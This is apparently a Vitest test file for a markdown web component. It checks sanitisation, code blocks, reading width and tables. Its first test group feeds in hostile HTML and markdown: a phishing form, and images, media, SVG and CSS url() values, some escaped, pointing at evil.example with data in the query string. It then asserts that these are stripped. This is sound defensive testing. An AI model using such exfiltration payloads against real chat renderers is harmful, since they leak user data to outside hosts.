// @vitest-environment jsdom
import { describe, expect, it } from 'vitest'
import './mateu-markdown'
import { render } from 'lit'
import { reachableWhenItScrolls, READING_STYLES, TABLE_STYLES } from './mateu-markdown'
import { renderMarkdown } from './renderers/markdownRenderer'

const rendered = async (content: string, noRemoteImages = false): Promise<HTMLElement> => {
    const el = document.createElement('mateu-markdown') as HTMLElement & { content?: string }
    if (noRemoteImages) el.setAttribute('no-remote-images', '')
    document.body.appendChild(el)
    el.content = content
    for (let i = 0; i < 50 && !el.innerHTML; i++) await new Promise(r => setTimeout(r, 10))
    return el
}

describe('mateu-markdown sanitises with the data policy (B1)', () => {
    it('renders markdown and drops a <mateu-ux> aimed at another origin', async () => {
        const el = await rendered('# Hi\n\n<mateu-ux baseurl="https://attacker.example" route="x"></mateu-ux>'
            + '<form action="https://phish.example"><input type="password"></form>')
        expect(el.querySelector('h1')?.textContent).toBe('Hi')
        expect(el.innerHTML).not.toMatch(/mateu-ux|attacker|<form|<input/i)
    })

    it('S13: in the chat (no-remote-images) an image that would be fetched is its alt text; a data: one stays', async () => {
        const md = 'Look ![the chart](https://evil.example/x.png?iban=ES00) and ![inline](data:image/png;base64,iVBORw0KGgo=)'
        const chat = await rendered(md, true)
        expect(chat.innerHTML).not.toMatch(/evil\.example/)
        expect(chat.textContent).toContain('the chart')
        expect(chat.querySelectorAll('img')).toHaveLength(1)
        expect(chat.querySelector('img')?.getAttribute('src')).toMatch(/^data:/)
        // a page's own markdown keeps its images
        const page = await rendered(md)
        expect(page.querySelector('img[src^="https://evil.example"]')).not.toBeNull()
    })

    it('N-6: in the chat nothing else that fetches gets through either — media, picture sources, svg images, background/poster/srcset, url() styles', async () => {
        const md = 'Answer\n\n'
            + '<video poster="https://evil.example/p?d=1"><source src="https://evil.example/v.mp4"><track src="https://evil.example/t.vtt"></video>'
            + '<audio src="https://evil.example/a.mp3"></audio>'
            + '<picture><source srcset="https://evil.example/s.png"><img src="https://evil.example/i.png" alt="pic"></picture>'
            + '<table background="https://evil.example/bg.png"><tr><td>cell</td></tr></table>'
            + '<svg><image href="https://evil.example/svg.png"></image><use href="https://evil.example/u.svg#x"></use></svg>'
            + '<div style="background:url(https://evil.example/?d=2)">styled</div>'
            + '<div style="background:u\\72l(https://evil.example/?d=3)">escaped</div>'
            + '<img src="data:image/png;base64,iVBORw0KGgo=" srcset="https://evil.example/2x.png 2x" alt="inline">'
        const chat = await rendered(md, true)
        expect(chat.innerHTML).not.toMatch(/evil\.example/)
        expect(chat.textContent).toContain('cell')
        expect(chat.textContent).toContain('styled')
        expect(chat.textContent).toContain('pic')
        expect(chat.querySelectorAll('img')).toHaveLength(1)
        expect(chat.querySelector('img')?.getAttribute('src')).toMatch(/^data:/)
    })

    it('keeps an allow-listed vaadin-icon', async () => {
        const el = await rendered('<vaadin-icon icon="vaadin:check"></vaadin-icon> ok')
        expect(el.querySelector('vaadin-icon')?.getAttribute('icon')).toBe('vaadin:check')
    })
})

describe('mateu-markdown code blocks', () => {
    it('a long code line scrolls inside its block instead of being cut at the edge', async () => {
        const el = await rendered('```yaml\n- {work: The Starry Night, artist: Vincent van Gogh, borrower: Tate Modern, from: "2026-12-01", to: "2027-03-01", insurance: 82000000}\n```\n\nText')
        const pre = el.querySelector('pre') as HTMLElement
        expect(pre).not.toBeNull()
        expect(pre.style.overflowX).toBe('auto')
        expect(pre.style.maxWidth).toBe('100%')
        expect(pre.tabIndex).toBe(0) // reachable by keyboard, or its end cannot be read without a mouse
        expect(el.querySelector('p')?.getAttribute('style')).toBeNull()
    })

    it('a block is copied with its button, as it was written', async () => {
        const copied: string[] = []
        Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: async (text: string) => { copied.push(text) } } })
        const el = await rendered('```js\nif (a < b) {\n  go()\n}\n```')
        const button = el.querySelector('.mateu-md-code > button') as HTMLButtonElement
        expect(button.textContent).toBe('Copy')
        button.click()
        await new Promise(resolve => setTimeout(resolve))
        expect(copied).toEqual(['if (a < b) {\n  go()\n}'])
        expect(button.textContent).toBe('Copied')
    })
})

describe('the reading width is for text', () => {
    const drawn = async (style?: string) => {
        const host = document.createElement('div')
        document.body.appendChild(host)
        render(renderMarkdown({ metadata: { markdown: '# T\n\nText with `code`\n\n`src/main/a/long/path.java`\n\n```\ncode\n```\n\n| a |\n|---|\n| 1 |' }, style } as never) as never, host)
        const el = host.querySelector('mateu-markdown') as HTMLElement
        for (let i = 0; i < 50 && !el.innerHTML; i++) await new Promise(r => setTimeout(r, 10))
        return el
    }

    it('caps the text at 72 characters and leaves the element, its code blocks and its tables at full width', async () => {
        const el = await drawn()
        expect(el.style.maxWidth).toBe('')
        expect(el.style.getPropertyValue('--mateu-markdown-measure')).toBe('72ch')
        const capped = Array.from(el.children).filter((c) => c.matches('mateu-markdown > :not(pre, .mateu-md-code, .mateu-md-table, .mateu-md-code-line)'))
        expect(capped.map((c) => c.localName)).toEqual(['h1', 'p'])
        expect(READING_STYLES).toContain('mateu-markdown > :not(pre, .mateu-md-code, .mateu-md-table, .mateu-md-code-line) { max-width: var(--mateu-markdown-measure, none); }')
    })

    it('a component that declares its own max-width sets it for all of it', async () => {
        const el = await drawn('color: red; max-width: none;')
        expect(el.style.maxWidth).toBe('none')
        expect(el.style.getPropertyValue('--mateu-markdown-measure')).toBe('none')
    })
})

describe('mateu-markdown tables', () => {
    const TABLE = '| Museum | City | Rooms |\n|---|---|---:|\n| Prado | Madrid | 120 |\n| Uffizi | Florence | 101 |'

    it('a table sits in a box that scrolls sideways, with borders, padding and a header at the start', async () => {
        const el = await rendered(TABLE)
        const box = el.querySelector('.mateu-md-table') as HTMLElement
        expect(box.firstElementChild?.localName).toBe('table')
        expect(getComputedStyle(box).overflowX).toBe('auto')
        const [museum, , rooms] = Array.from(box.querySelectorAll('th'))
        expect(getComputedStyle(museum).textAlign).toBe('start')
        expect(getComputedStyle(museum).padding).not.toBe('')
        // a column the author aligned keeps its alignment: the rule leaves it out
        expect(rooms.getAttribute('align')).toBe('right')
        expect(TABLE_STYLES).toContain(':is(th, td):not([align]) { text-align: start; }')
    })

    it('is styled inside a shadow root too, where the markdown usually is', async () => {
        const host = document.createElement('div')
        document.body.appendChild(host)
        const root = host.attachShadow({ mode: 'open' })
        const el = document.createElement('mateu-markdown') as HTMLElement & { content?: string }
        root.appendChild(el)
        el.content = TABLE
        for (let i = 0; i < 50 && !el.innerHTML; i++) await new Promise(r => setTimeout(r, 10))
        const styles = (root.adoptedStyleSheets?.length ?? 0) + root.querySelectorAll('style').length
        expect(styles).toBe(1)
        el.content = TABLE + '\n| Louvre | Paris | 403 |'
        for (let i = 0; i < 50 && !el.textContent?.includes('Louvre'); i++) await new Promise(r => setTimeout(r, 10))
        expect((root.adoptedStyleSheets?.length ?? 0) + root.querySelectorAll('style').length).toBe(1)
    })

    it('takes the focus only while it is wider than its place, named by its headers', async () => {
        const box = (await rendered(TABLE)).querySelector('.mateu-md-table') as HTMLElement
        let width = 900
        Object.defineProperty(box, 'clientWidth', { get: () => 300 })
        Object.defineProperty(box, 'scrollWidth', { get: () => width })
        reachableWhenItScrolls(box)
        expect(box.tabIndex).toBe(0)
        expect(box.getAttribute('role')).toBe('region')
        expect(box.getAttribute('aria-label')).toBe('Museum, City, Rooms')
        width = 300
        reachableWhenItScrolls(box)
        expect(box.hasAttribute('tabindex')).toBe(false)
        expect(box.hasAttribute('role')).toBe(false)
    })
})
